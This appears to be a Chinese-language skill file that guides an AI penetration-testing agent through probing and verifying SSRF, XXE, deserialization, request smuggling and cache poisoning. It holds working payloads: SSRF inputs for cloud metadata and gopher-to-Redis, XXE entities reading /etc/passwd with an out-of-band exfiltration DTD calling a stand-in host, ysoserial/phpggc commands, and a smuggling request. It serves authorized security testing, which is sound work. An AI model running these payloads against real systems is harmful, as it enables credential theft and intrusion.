---
name: web-ssrf-xxe-deser
description: SSRF、XXE、反序列化、HTTP请求走私与缓存投毒的判据、探测与三态验收
---

# SSRF / XXE / 反序列化 / 请求走私与缓存投毒（web-ssrf-xxe-deser）

> 一句话：**这一类漏洞的共同点是"服务端替攻击者去取、去解析、去反序列化"。判据只有一条：受控的外部地址被真实访问、外部实体被真实展开、或序列化字节被真实还原成对象并触发副作用。**

## 适用边界

- 适用：服务端会发起请求的入口（URL 抓取、webhook、图片/链接代理、PDF/截图渲染、导入器、通知回调）；XML 解析入口（SOAP、SVG、DOCX/XLSX、RSS 等普通 XML）；可见序列化字节的 cookie/参数/缓存/队列；存在前后端代理链且想验证请求边界不一致。
- 适用：黑盒探测与灰盒（能读解析器配置、反序列化调用点）并用。
- 不适用：纯客户端 SSRF（浏览器发起）→ XSS/CSRF 类；SQL/模板/命令注入 → `web-injection-rce`；越权访问 → 访问控制类。
- 不适用：没有可控回调基础设施时的"盲"结论——只能记 open_proof_gap，不能写 confirmed。

## 核心原理

1. **SSRF 是目标分类问题**：校验的是主机名文本还是解析后的地址、是否覆盖 IPv4 映射 IPv6/十进制/八进制/十六进制、是否跟随后端重定向、DNS 解析与连接是否同一地址。字符串黑名单挡不住地址表示法。
2. **XXE 是解析器特性开关问题**：DTD 处理、外部实体、外部 DTD、XInclude、XSLT 文档函数是否开启；默认值随库与版本变化。
3. **反序列化是类型还原问题**：不可信字节进入 `readObject`/`unserialize`/`pickle.loads`/`BinaryFormatter`/JSON type tag 等；利用依赖 classpath 上的 gadget 链，链是否成立取决于依赖版本。
4. **请求走私是两份解析器的分歧**：前后端对 `Content-Length` 与 `Transfer-Encoding` 的取舍、对畸形头的容忍、HTTP/2 降级，导致同一段字节被切成不同请求。
5. **缓存投毒是键与响应变体不一致**：响应受某个输入影响，但该输入不在缓存键里；或私有响应被公共缓存。

## SSRF：边界探测矩阵

| 探测目标 | 输入样例 | 判读 |
| --- | --- | --- |
| 回环 | `http://127.0.0.1:PORT/`、`http://localhost:PORT/`、`http://[::1]:PORT/`、`http://0.0.0.0:PORT/` | 返回内部服务 banner/内容，或响应时间/状态与外部不同 |
| 地址变体 | `http://2130706433:PORT/`（十进制）、`http://0177.0.0.1/`（八进制）、`http://0x7f000001/`（十六进制） | 绕过仅匹配 `127.0.0.1` 字符串的过滤 |
| 用户信息/解析歧义 | `http://target.example@127.0.0.1:PORT/`、`http://127.0.0.1:PORT#@target.example/` | 解析器与校验器取值不同 |
| 重定向 | 外部 URL 返回 302 到 `http://127.0.0.1:PORT/` | 后端跟随重定向且未复检 = 成立 |
| DNS 重绑定 | 自建权威 DNS 域名：第一次解析到公网 IP、第二次到 `127.0.0.1`（`rebind.example.com`） | 校验与连接使用不同次解析 |
| 云元数据 | `http://169.254.169.254/latest/meta-data/`；IMDSv2 需先 PUT token 再带 `X-aws-ec2-metadata-token` | 返回实例角色/凭证/用户数据 |
| 协议 | `file:///etc/passwd`、`gopher://127.0.0.1:6379/_PING`、`dict://127.0.0.1:6379/INFO` | 非 HTTP 处理器未禁用 |
| 带外确认 | `http://<unique>.oast.example.com/` | 回调日志命中即证明服务端发起请求 |

- 回显型：响应体直接带回抓取内容（元数据、内网页面），一次即 confirmed。
- 盲型：用 `interactsh-client` 起回调域名，把唯一子域塞进参数；命中后再用时间差或 gopher 打内网服务；只有"页面变慢"不算。
- 工具：`SSRFmap -r req.txt -p <param> -m readfiles`；`Gopherus` 生成 gopher 载荷；`curl` 逐条验证。

### SSRF 入口发现

- 参数名候选：`url`、`uri`、`link`、`src`、`image`、`avatar`、`webhook`、`callback`、`redirect`、`next`、`feed`、`proxy`、`import`、`fetch`、`target`、`host`、`domain`、`path`。
- 位置：查询串、JSON body、multipart 文件字段、`X-Forwarded-*`/`Referer` 头、Cookie、上传文件的远程引用。
- 入口类型：URL 预览/抓取、头像/图片代理、PDF/截图渲染（HTML→PDF 的派生请求）、webhook 测试、RSS/Atom 导入、OAuth/OIDC 元数据、SVG 内引用。

```bash
# 回显型快速确认：响应体里是否带回抓取内容
curl -s "http://target.example/api/fetch?url=http://127.0.0.1:8080/health"
# 盲型：唯一子域 + 回调日志
interactsh-client -v
curl -s "http://target.example/api/fetch?url=http://<unique>.oast.example.com/"
```

## XXE：带内与盲打判据

| 类型 | 载荷骨架 | 成立判据 |
| --- | --- | --- |
| 带内实体 | `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>` | 响应体出现文件内容 |
| 带内（PHP filter） | `<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">` | 响应出现 base64，解码后是文件 |
| 盲打 OOB | 外部 DTD：`<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://oast.example.com/?x=%file;'>">%eval;%exfil;` | 回调日志里出现文件内容或至少命中 |
| 盲打（参数实体） | 请求内 `<!ENTITY % xxe SYSTEM "http://oast.example.com/e.dtd">%xxe;` | 回调命中外部 DTD 请求 |
| XInclude | `<xi:include href="file:///etc/passwd" parse="text"/>` | 响应包含文件内容 |
| 报错型 | 引用不存在的本地 DTD 路径触发报错 | 错误信息泄露内容或路径 |

- 发送时带 `Content-Type: application/xml`；JSON 接口也试 `application/xml` 与 `text/xml`（部分框架自动转换）。
- 非 XML 入口：SVG 上传、DOCX/XLSX（改 `[Content_Types].xml` 或 `document.xml`）、SOAP envelope。
- 工具：`xxeserv`/`XXEinjector`；盲打必须有自己的 OAST 域名或 `interactsh-client`。
- 误报：仅回显 `&xxe;` 字面量、或解析器报"实体未定义"→ 未开启实体，记 ruled_out 并写明解析器与开关。

### 盲打最小请求示例

```http
POST /api/import HTTP/1.1
Host: app.example.local
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://oast.example.com/e.dtd">%xxe;]>
<foo>test</foo>
```

- 外部 DTD 内容：`<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://oast.example.com/?x=%file;'>">%eval;%exfil;`
- 若文件内容含换行/特殊字符导致回调失败，改用 PHP filter 的 base64 输出，或改用报错型/带内。

### 解析器开关对照

| 解析器 | 关键开关 | 默认/观察 |
| --- | --- | --- |
| libxml2 (PHP) | `LIBXML_NOENT`、`LIBXML_DTDLOAD` | 默认不加载外部实体；传 NOENT 即展开 |
| Python lxml | `resolve_entities`、`no_network` | 旧版默认 resolve_entities=True |
| Java DocumentBuilder | `disallow-doctype-decl`、`external-general-entities` | 未设置即可能展开 |
| .NET XmlReader | `DtdProcessing`、`XmlResolver` | DtdProcessing=Prohibit 才安全 |
| 通用 | 实体展开后是否回显/报错 | 决定带内还是盲打 |

## 反序列化：格式识别与链查表

| 格式 | 魔数/特征 | 识别方法 | 利用工具 |
| --- | --- | --- | --- |
| Java 原生 | `AC ED`（base64 `rO0`） | `base64 -d \| xxd \| head` | `ysoserial` |
| PHP | `O:`、`a:`、`s:`、`i:` 加长度 | 直接看字符串 | `phpggc` |
| Python pickle | `80 04 95`（base64 `gASV`） | 看 opcode `(lp0` | `pickle` 手工构造 |
| .NET BinaryFormatter | `00 01 00 00 00 FF FF FF FF 01`（`AAEAAAD`） | base64 解码看长 `FF` | `ysoserial.exe`（.NET 版） |
| .NET ViewState | `FF 01`（`/w`） | 表单隐藏域 | `ysoserial.exe -g ViewState` |
| Node | `_$$ND_FUNC$$_` | 字符串里找函数标记 | `node-serialize` 链 |
| Ruby Marshal | `04 08`（`BAgK`） | 解码看头字节 | 已知 gadget 链 |

- 先定位不可信字节的入口：cookie、隐藏字段、API 参数、缓存键、消息队列、上传文件。
- 链选择：`kb_search("deserialization java php python")` → `kb_show(id)` 看各链依赖与版本要求；确认目标 classpath/依赖版本后再生成载荷。
- 验证：用无害动作确认反序列化发生——DNS/HTTP 回调、`sleep`、写入可访问的标记文件；不要一上来打命令。
- 工具：`java -jar ysoserial.jar <gadget> "<cmd>" | base64`；`phpggc <chain> <func> <arg>`；`ysoserial.exe -g <gadget> -f <formatter> -c "<cmd>"`。

| 语言 | 不可信字节入口 | 利用前提 |
| --- | --- | --- |
| Java | `ObjectInputStream.readObject`、RMI、HTTP 头（如 rememberMe） | 有 commons-collections 等 gadget 依赖 |
| PHP | `unserialize()`、`phar://` 触发 | 有可利用的 `__destruct`/`__wakeup` 类 |
| Python | `pickle.loads`、`yaml.load`（非 safe_load） | 目标类可被 pickle 还原 |
| .NET | `BinaryFormatter`、`LosFormatter`、ViewState | gadget 与 machineKey 条件 |
| Node | `node-serialize` 的 `_$$ND_FUNC$$_` | 反序列化后调用函数 |

## 请求走私与缓存投毒：先认代理链

| 项 | 探测 | 判读 |
| --- | --- | --- |
| 前端/后端 | `curl -sI` 看 `Server`、`Via`、`X-Cache`、`CF-*` 类头；`nmap -sV -p 80,443` | 存在 CDN/反代才谈走私与投毒 |
| CL.TE | 前端用 `Content-Length`、后端用 `Transfer-Encoding` | 构造 `0\r\n\r\nSMUGGLED`，看下一个请求是否被污染 |
| TE.CL | 前端用 TE、后端用 CL | chunk 大小与后端解析不一致 |
| TE.TE | 混淆 `Transfer-Encoding: xchunked`、大小写、空格、双头 | 一端忽略 TE、另一端处理 |
| HTTP/2 降级 | h2 前端 → h1 后端 | 伪头/连接头处理不一致 |
| 缓存键 | 对比带与不带 `X-Forwarded-Host`、`X-Host`、`X-Original-URL` 的响应 | 响应变但缓存键不变 = 可投毒 |
| 缓存欺骗 | 私有页面加 `.css`/`;.js`/`%2f` 后缀 | 公共缓存存下私有内容 |

```http
POST / HTTP/1.1
Host: app.example.local
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

- 判读：前端按 CL 读完 13 字节、后端按 TE 把 `SMUGGLED` 当成下一个请求的开头，则下一次普通请求的响应会错位；TE.CL 相反，chunk 大小要按后端 CL 重算。
- 只对自有环境验证；发送原始字节用 `nc`/`openssl s_client` 或 Burp，禁用自动 Content-Length 修正。
- 工具：Burp "HTTP Request Smuggler" 扩展、`smuggler`（Python）；走私验证优先用"时序 + 差异响应"而非打真实用户。
- 投毒验证：带唯一标记头请求 → 再发普通请求看是否命中被污染缓存；确认后立即记录 `Cache-Control`、`Age`、`Vary`。
- 安全边界：只在自有测试对象/测试账号上做；不构造影响其他用户的跨用户走私 payload。

## 工具与 KB 查表时机

- SSRF 先 `kb_search("ssrf protocol smuggling and cloud imds")`；XXE 用 `kb_search("xxe oob exfil and error based")`；反序列化用 `kb_search("deserialization java php python")`；走私/缓存用 `kb_search("http smuggling and cache poisoning")`；Node 原型链用 `kb_search("nodejs prototype pollution gadgets")`。命中即 `kb_show(id)` 读全文。
- 目标栈已知时先 `kb_search("<栈> <类> version")` 再决定载荷；命中云元数据凭据时协同 `load_skill("cloud-k8s-audit")`，需查反序列化/注入代码链路时协同 `load_skill("web-source-audit")`，需叠加命令/表达式注入时协同 `load_skill("web-injection-rce")`。
- `kb_show` 只用 `kb_search` 返回的 id；KB 无命中再自行构造并在结论里标注"无 KB 条目"。

## 领域自然分裂点

- `subagent_spawn(board_scope="new", scope_title="<战区名>", skills=[...])`：发现新的独立主机/内网地址、独立解析服务、独立回调基础设施需求；绑定 `skills=["web-ssrf-xxe-deser"]`，命中云元数据凭据或需补指纹时组合 `skills=["web-ssrf-xxe-deser", "cloud-k8s-audit"]` 或 `skills=["web-ssrf-xxe-deser", "web-recon"]`。
- `subagent_fork`：同一入口 2 条以上独立假设（回显型 vs 盲型；带内 XXE vs 盲打；CL.TE vs TE.CL；Java 链 vs PHP 链）时同房分叉，各自带基线与回调记录，绑定 `skills=["web-ssrf-xxe-deser"]`。
- 触发词："这个参数可能走的是另一条抓取路径""两种解析器解释不一致""两种链都说得通"。
- 原节点在跑就 `send_message`，不重复 spawn。

## 三态验收标准

- **confirmed**：独立可复现的真实影响：回调日志命中唯一子域、响应含真实文件/元数据内容、序列化载荷触发回调或延时、走私导致下一请求响应错位/缓存被污染且第二次请求复现。证据含原始请求/响应、回调时间戳、重复次数。
- **ruled_out**：点名阻断点：目标分类在解析后地址上做（`ipaddress` 判定 + 连接同一地址）、解析器 `disallow-doctype-decl`/外部实体关闭、反序列化只走白名单类型、前端重写 `Transfer-Encoding`、缓存键含该头。只写"应该修了"不算。
- **open_proof_gap**：WAF/403、无回调域名、无测试账号、目标不可达、出网被限——保留复现步骤 + 缺口说明，不静默丢弃。

### 常见误报排除

| 现象 | 为什么不是漏洞 | 还需要什么 |
| --- | --- | --- |
| 参数里放 URL 返回 200，但无抓取内容 | 只是被当普通字符串 | 回调命中或内容回显 |
| 请求 `file://` 返回 400 | 协议被拒 | 换 http/gopher 或记录 ruled_out |
| XXE 回显 `&xxe;` 原文 | 实体未展开 | 解析器开启 DTD/实体的证据 |
| 反序列化报 ClassNotFound | 目标无该 gadget 依赖 | 换链或记 ruled_out |
| 走私探测响应乱序但无法复现 | 网络/连接复用噪声 | 至少 3 次稳定复现 |
| 缓存响应变了但没存进缓存 | 仅回显差异 | 第二次无头请求仍命中污染内容 |

## 证据采集模板

- 每个候选点保存：`<case>/request.http`、`<case>/response-1.txt`、`<case>/response-2.txt`、`<case>/callback.log`、`<case>/decoded.bin`。
- 记录：入口参数、载荷、回调时间戳、重复次数、目标出网/协议限制。
- 结论行：`[confirmed|ruled_out|open_proof_gap] <点> | 类型 | 影响 <一句话> | 证据 <路径> | 阻断位置 <函数/行/响应>`。

## 完成清单

- [ ] SSRF：回环/变体/重定向/DNS 重绑定/元数据/协议/带外七类都试过
- [ ] XXE：带内与盲打各一组，注明解析器与开关状态
- [ ] 反序列化：格式已识别，链已用 kb_search 核对依赖版本
- [ ] 走私/缓存：已确认代理链，有稳定复现证据
- [ ] 回调基础设施（OAST）与唯一标记已使用，日志已保存
- [ ] 每个结论标注 confirmed/ruled_out/open_proof_gap 及证据路径
